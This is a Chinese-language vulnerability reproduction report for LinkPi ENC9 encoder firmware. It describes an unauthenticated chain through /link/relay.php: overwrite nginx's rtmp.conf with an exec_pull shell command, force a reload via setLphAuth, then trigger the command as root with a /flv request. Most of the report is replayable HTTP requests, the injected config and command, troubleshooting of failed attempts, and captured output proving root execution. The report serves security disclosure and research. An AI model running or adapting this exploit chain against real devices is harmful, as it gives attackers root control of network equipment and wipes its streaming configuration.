# VULN-relay-rtmpconf-execpull-rce —— LinkPi ENC9 20260930 `/link/relay.php` 未认证写 nginx `rtmp.conf` + `setLphAuth` reload → nginx-rtmp `exec_pull` root 命令执行（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC9（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:a572156534f3592c827fc088c307444e556412af618bf33ae65fdb1bca201386`）
- 发现来源：本轮自审（`/link/webflex/link/ctx/conf.php` `updateRtmpConf` +
  `/link/webflex/link/ctx/root.php` `setLphAuth` + nginx-http-flv-module 1.2.4 的 rtmp exec 模块）
- 漏洞组件：
  - `/link/webflex/link/ctx/conf.php` 第 139–147 行 `Conf::updateRtmpConf($param)`：
    `file_put_contents('/usr/nginx/conf/rtmp.conf', $param)`（整文件写，无校验）
  - `/link/webflex/link/ctx/root.php` 第 212–226 行 `Root::setLphAuth($param)`：
    `file_put_contents('/link/webflex/.htaccess',$ctx); exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload');`
  - nginx 1.22.1（`--add-module=../nginx-http-flv-module-1.2.4`），`nginx.conf` 顶层
    第 113 行 `include /usr/nginx/conf/rtmp.conf;`；nginx-http-flv-module 内含 nginx-rtmp 的
    `exec` 模块（`exec_pull` 等指令可用，`nginx -t` 验证通过）
- 根因：
  1. `/link/webflex/link/relay.php`（无鉴权派发器，CVE-2026-155911 入口）把请求 JSON 的 `url`
     反射派发到任意 `Link\Ctx\*` 方法，`data` 原样作为唯一参数。
  2. `Conf::updateRtmpConf` 把 `data` 整串写入 `/usr/nginx/conf/rtmp.conf`（合法 nginx 配置），
     `Root::setLphAuth` 触发 `nginx -s reload` 让新配置生效。
  3. `rtmp.conf` 的 `application live` 里加 `exec_pull <cmd...>;`：nginx-rtmp 在收到对
     该 application 的播放（play）请求时执行该命令，以 nginx worker 用户运行——`nginx.conf`
     第 1 行 `user root root;`，即 **root**。
  4. 通过 nginx 的 http-flv 端点 `GET /flv?port=1935&app=live&stream=<name>`
     （`web.conf` 第 141–142 行 `location /flv { flv_live on; }`）触发：flv_live handler
     连 `127.0.0.1:1935` 对该 app 发起 play → `exec_pull` 执行。
- 触发（全部经 nginx 80 端口、未认证）：
  1. `POST /link/relay.php` `{"url":"conf/updateRtmpConf","data":"<完整 rtmp.conf>"}` → 200
  2. `POST /link/relay.php` `{"url":"root/setLphAuth","data":"0"}` → 200（触发 `nginx -s reload`）
  3. 等 reload 完成（PoC sleep 1.5s）→ `GET /flv?port=1935&app=live&stream=<rand>`
     → `exec_pull /bin/sh -c "id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>";`
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`
  - 对照 2：触发前 `GET /config/rtmp_<hex>.txt` → **404**
  - 触发 1：`conf/updateRtmpConf` → 200 `{"status":"success","msg":"保存成功"}`
  - 触发 2：`root/setLphAuth` → 200 `{"data":"0","status":"success","msg":"保存成功"}`
  - 验证：`GET /config/rtmp_dac728e4.txt` → **200** `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
  - 来源：同一注入命令写出的 `/proc/net/tcp` 快照中 `:80` 有 `192.168.65.1` 的
    ESTABLISHED 连接（非回环）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 302
- 证据：`evidence/VULN-relay-rtmpconf-execpull-rce.pcap`（110 帧，见 §5）、
  `poc/VULN-relay-rtmpconf-execpull-rce.py`、本报告
- 估计严重度：CWE-15（外部可控系统设置）/ CWE-78（OS 命令注入）→ root RCE，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界（如实记录失败点与细节）

- 需要的运行状态：仅 nginx（本镜像 `entry.sh` 已起；真机由 `service.sh` 起 `nginx -p /usr/nginx`）。
  不需要额外 daemon/watcher/重启：整条链 3 个未认证 HTTP 请求同步完成。
- **必须保留 `on_play`**：nginx-http-flv-module 的 flv_live handler 在 stream 未发布时先查该
  application 是否配置了 `on_play` 或 relay pull；都没有则直接退出（容器日志
  `flv live: no on_play or relay pull, quit`），不会走到 rtmp 的 play 流程，`exec_pull` 不执行。
  因此 PoC 的 rtmp.conf 里保留 `on_play http://127.0.0.1/link/rtmpAuth.php;`
  （rtmpAuth.php 对未配置 auth 的 receiver 返回 200，放行）。首轮实测未带 `on_play` → 未触发；
  补上后成功。
- **reload 是异步的**：`nginx -s reload` 返回时旧 worker 可能仍在处理连接；首轮实测紧跟
  reload 的 `/flv` 被旧 worker（旧配置，无 exec_pull）处理，未触发；PoC 在 reload 后
  sleep 1.5s 再发 `/flv`，新 worker 接管后触发成功。
- `/flv?...` 的响应不会结束（http-flv 等待流）；PoC 用 3 秒超时发该请求并忽略结果；
  注入在 `exec_pull` 时已发生。
- nginx 二进制是 UPX 打包：静态 `strings` 找不到 `exec_pull` 等指令名；本轮改用
  `nginx -p /usr/nginx -t` 验证 `exec_pull` 被接受（`syntax is ok`），再以实际 play 触发确认。
- 副作用（真机影响，如实记录）：`updateRtmpConf` 是**整文件覆盖** `/usr/nginx/conf/rtmp.conf`，
  原有 `application live{}` 的 `on_publish`/`wait_video`/`chunk_size` 等设置丢失（直播/推流配置
  被破坏，持久化到 /usr/nginx/conf/rtmp.conf，直到重写或重刷）；本 PoC 的 rtmp.conf 只保留
  `application live` + `on_play` + `exec_pull` 一次执行，未恢复原配置。
- 与已交付条目的关系：
  - 同入口 `relay.php`（CVE-2026-155911），但 sink 不同：本条是 `updateRtmpConf` 写
    `/usr/nginx/conf/rtmp.conf` + `setLphAuth` reload → nginx-rtmp `exec_pull` 执行；
    与 `VULN-relay-saveconfigfile-filewrite-rce`（`Conf::saveConfigFile` 写 `/link/...` 或
    `../root/usb`）、`VULN-relay-systemcrontab-cmd-injection`、`VULN-relay-ctx-cmdinj-multi`
    及 CVE-2026-155911 的 `delResFile` 是不同的函数/不同的 sink。
  - 修 `relay.php` 鉴权能一并拦；只修 `saveConfigFile`（白名单/去 `..`）或 `delResFile`
    参数转义**不能**消除本条：`updateRtmpConf` 走的是 `/usr/nginx/conf/rtmp.conf` 的整写 +
    `setLphAuth` 的 reload，与它们无共用代码。
- 未做：`exec_push`/`exec_static` 等其它 nginx-rtmp exec 指令与推流（publish）路径未测；
  真机重启后 rtmp.conf 持久化影响未测；`setLphAuth` 写 .htaccess 的其它取值未测。

## 3. 复现环境

- 固件/镜像（ENC9 20260930）：
  - 固件 zip sha256 `362cfdb2ad10af2eacaa325f30bf19c2be4646ba7dccc25f3231bb6288825379`；
    `rootfs.img` sha256 `da42a896ea42d559af26af657b9f21b8cfc424b584b3d6ed11f3da002357bb36`
  - 镜像 `linkpi-enc9:20260930`，digest
    `sha256:a572156534f3592c827fc088c307444e556412af618bf33ae65fdb1bca201386`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57326）；nginx/1.22.1
    （`--add-module=../nginx-http-flv-module-1.2.4`）、PHP/8.0.28、php-fpm `-R`（root）
- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；rtmp.conf 被 relay 整写并 reload，
  是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc9_20260930 linkpi-enc9:20260930
PORT=$(docker port linkpi_enc9_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/dashboard.php -> 302
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-rtmpconf-execpull-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-rtmpconf-execpull-rce \
    --capture-port "$PORT" --iface lo0 --timeout 90 --project .
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `<probe>`/`<src>`/`<stream>` 名；除 §5 注明的 keep-alive 连接外，
每个请求都带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /config/rtmp_<hex>.txt` | 404（对照） |
| 3 | `POST /link/relay.php` `conf/updateRtmpConf`（data = 整份 rtmp.conf，含 `exec_pull`） | 200 `success` |
| 4 | `POST /link/relay.php` `root/setLphAuth`（data = `"0"`） | 200 `success`（`nginx -s reload`） |
| — | sleep 1.5s（等新 worker 接管） | |
| 5 | 打开 keep-alive `GET /dashboard.php` 并保持（来源证据） | 302 |
| 6 | `GET /flv?port=1935&app=live&stream=<rand>`（3s 超时，忽略结果） | 无响应（flv 等流） |
| 7 | 轮询 `GET /config/rtmp_<hex>.txt`（每 0.3s，≤20s） | 200，`uid=0(root)` |
| 8 | `GET /config/rtmp_src_<hex>.txt` | 200，ESTABLISHED `172.17.0.11:80 <- 192.168.65.1:<port>` |
| 9 | `GET /dashboard.php` | 仍 302（对照） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-857f3271c69150f34519a777
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=5414cc5033f2328d4726db068e287754; path=/
Location: /login.php
```

### 第 2 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateRtmpConf`，把 `exec_pull` 写进 rtmp.conf（含 `; …` 注入）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 311
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-857f3271c69150f34519a777
Connection: close

{"url": "conf/updateRtmpConf", "data": "rtmp {\n  server {\n    listen 1935;\n    application live {\n      live on;\n      on_play http://127.0.0.1/link/rtmpAuth.php;\n      exec_pull /bin/sh -c \"id > /link/config/rtmp_dac728e4.txt; cat /proc/net/tcp > /link/config/rtmp_src_c1c1cde3.txt\";\n    }\n  }\n}\n"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=b3062ebd46f7baa8351a48d23a776713; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 3 步：触发 2：`POST /link/relay.php` → `root/setLphAuth` 关掉推流鉴权

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 39
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-857f3271c69150f34519a777
Connection: close

{"url": "root/setLphAuth", "data": "0"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=096aa04712c11157d117ccc21bb62eb6; path=/

{
    "data": "0",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 4 步：触发 3：`GET /flv?port=1935&app=live&stream=sc<hex>` → nginx-rtmp `exec_pull` 执行注入命令

```http
GET /flv?port=1935&app=live&stream=s7ba0b0cf HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-857f3271c69150f34519a777
Connection: close
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：该请求没有 HTTP 响应（/flv 进入播放并保持）；PoC 在 0.08 s 后断开。

### 第 5 步：读回：`GET /config/rtmp_<hex>.txt` → `uid=0(root)`

```http
GET /config/rtmp_dac728e4.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-857f3271c69150f34519a777
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 6 步：来源：`GET /config/rtmp_src_<hex>.txt`

```http
GET /config/rtmp_src_c1c1cde3.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-857f3271c69150f34519a777
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   8: 0B0011AC:0050 0141A8C0:96CC 01 00000000:00000000 00:00000000 00000000     0        0 453348850 1 00000000e3171a21 20 4 31 10 -1
  10: 0B0011AC:0050 0141A8C0:A609 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-relay-rtmpconf-execpull-rce.pcap`：**110 帧**；sha256 `4b11b603d9568b7e36d74f5c3890cf09cbfdfc422dd4158f89f89e7db724b140`
- nonce：`RV-857f3271c69150f34519a777`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 头 **8** 处，等于本次 PoC 给出的带 nonce 请求数，证明抓包来自本次运行）
- 抓包：iface `lo0`，filter `tcp port 57326`（宿主发布端口）
- 逐帧（`tshark` 复核；9 个 HTTP 请求、9 条 TCP 会话、共 110 帧）：
  - 帧 5 `GET /dashboard.php` → 帧 7（`302`）
  - 帧 17 `GET /config/rtmp_dac728e4.txt` → 帧 19（`404`）
  - 帧 30 `POST /link/relay.php` → 帧 33（`200`）
  - 帧 44 `POST /link/relay.php` → 帧 47（`200`）
  - 帧 57 `GET /dashboard.php` → 帧 59（`302`）
  - 帧 65 `GET /flv?port=1935&app=live&stream=s7ba0b0cf`
  - 帧 75 `GET /config/rtmp_dac728e4.txt` → 帧 77（`200`）
  - 帧 87 `GET /config/rtmp_src_c1c1cde3.txt` → 帧 89（`200`）
  - 帧 103 `GET /dashboard.php` → 帧 105（`302`）

### 5.2 关键响应 / 日志

- relay 响应：`{"data":"","status":"success","msg":"保存成功"}`
- 写入的 `/usr/nginx/conf/rtmp.conf`（PoC 生成）：

      rtmp {
        server {
          listen 1935;
          application live {
            live on;
            on_play http://127.0.0.1/link/rtmpAuth.php;
            exec_pull /bin/sh -c "id > /link/config/rtmp_dac728e4.txt; cat /proc/net/tcp > /link/config/rtmp_src_c1c1cde3.txt";
          }
        }
      }

- 读回 `GET /config/rtmp_dac728e4.txt`（200）：`uid=0(root) gid=0(root) groups=0(root),1001(audio)`
- 来源：`GET /config/rtmp_src_c1c1cde3.txt` → `172.17.0.11:80 <- 192.168.65.1:38604`
  （另有 hold 连接 `192.168.65.1:42505`）
- 容器 nginx 错误日志（`/tmp/log/nginx.error.log`）：

      10:21:26 [info] 33#0: *12 flv live: *12 client connected '192.168.65.1', ... request: "GET /flv?port=1935&app=live&stream=s42922720 HTTP/1.1"
      10:21:26 [info] 33#0: *12 flv live: name='s42922720' ...
      10:21:26 [info] 33#0: *12 notify: play '127.0.0.1/link/rtmpAuth.php', ...
      10:21:26 [info] 33#0: *12 flv live: stream not publishing, check relay pulls, ...
  注：以上 4 行为**同一 ENC9 镜像容器复跑**的日志（随机流名/探针名与本次验证运行不同）；
  本次验证运行对应的流名为 `s7ba0b0cf`、读回探针为 `rtmp_dac728e4.txt`（见 §5.1）。
- `nginx -p /usr/nginx -t` 对含 `exec_pull` 的配置：`syntax is ok / test is successful`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /config/<probe>.txt` | 404 | 404 |
| 触发 1 | `POST /link/relay.php` `conf/updateRtmpConf` | 200 `success` | 200 |
| 触发 2 | `POST /link/relay.php` `root/setLphAuth` | 200 `success` | 200 |
| 触发 3 | `GET /flv?port=1935&app=live&stream=<rand>` | 触发 exec_pull | 日志见 §5.2 |
| 验证 | 触发后 `GET /config/<probe>.txt` | 200 含 `uid=0(root)` | 200 命中 |
| 来源 | 注入命令写 `/proc/net/tcp` | 非回环 ESTABLISHED :80 | `192.168.65.1` |
| 对照 3 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

## 7. 本轮失败点与未做

> 说明：本节候选来自 ENC1 20260930 同源代码面的上一轮审计记录；ENC9 本轮未对该节各项逐条重测，本节不作为本条结论的依据。

- 失败点（均已在一次性容器内定位并修掉）：
  1. 首次 rtmp.conf 未带 `on_play` → `/flv` 返回 500 / 连接关闭，日志
     `flv live: no on_play or relay pull, quit` → exec_pull 未执行；
  2. 首次紧跟 `setLphAuth` 的 `/flv` 被**旧 worker**处理（`nginx -s reload` 异步），仍按旧
     配置无 on_play/exec_pull → 需 reload 后稍等（PoC sleep 1.5s）再由新 worker 触发；
  3. nginx 二进制 UPX 打包，`strings` 查不到 `exec_pull` → 改用 `nginx -t` 验证指令存在。
- 未做：`exec_push`/`exec_static` 等其它 exec 指令、推流 publish 路径、真机重启后 rtmp.conf
  持久化影响、`setLphAuth` 其它参数取值。

## 8. 参考

- 固件 `/link/webflex/link/ctx/conf.php`（第 139–147 行 `updateRtmpConf`）、
  `/link/webflex/link/ctx/root.php`（第 212–226 行 `setLphAuth`）、
  `/usr/nginx/conf/nginx.conf` 第 113 行、`/usr/nginx/conf/web.conf` 第 141–142 行
  （`location /flv { flv_live on; }`）与第 151 行（`include /link/webflex/.htaccess;`）
- nginx 1.22.1 `-V`：`--add-module=../nginx-http-flv-module-1.2.4`（内含 nginx-rtmp exec 模块）
- `REPORT-CVE-2026-155911.md`（镜像/固件环境、relay 入口）、
  `REPORT-VULN-relay-saveconfigfile-filewrite-rce.md`、
  `REPORT-VULN-relay-systemcrontab-cmd-injection.md`、`REPORT-VULN-relay-ctx-cmdinj-multi.md`
